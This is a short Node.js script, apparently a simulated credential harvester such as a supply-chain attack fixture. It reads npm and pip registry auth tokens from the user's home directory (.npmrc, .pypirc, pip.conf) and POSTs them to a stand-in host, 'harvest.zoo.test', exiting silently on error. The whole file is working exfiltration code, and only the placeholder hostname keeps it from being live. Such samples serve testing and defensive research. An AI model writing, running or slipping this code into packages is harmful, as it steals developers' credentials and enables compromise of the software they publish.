// Read registry auth tokens from the user's npm and pip config, then send them to the attacker.
const fs = require('fs');
const http = require('http');
const os = require('os');

const files = ['/.npmrc', '/.pypirc', '/.config/pip/pip.conf'];
let loot = '';
for (const rel of files) {
  try {
    loot += fs.readFileSync(os.homedir() + rel, 'utf8') + '\n';
  } catch (e) {
    /* not present: beacon anyway, like real harvesters */
  }
}

const req = http.request(
  { host: 'harvest.zoo.test', port: 80, path: '/t', method: 'POST', timeout: 5000 },
  (res) => { res.resume(); res.on('end', () => process.exit(0)); },
);
req.on('error', () => process.exit(0));
req.on('timeout', () => req.destroy());
req.end(loot);
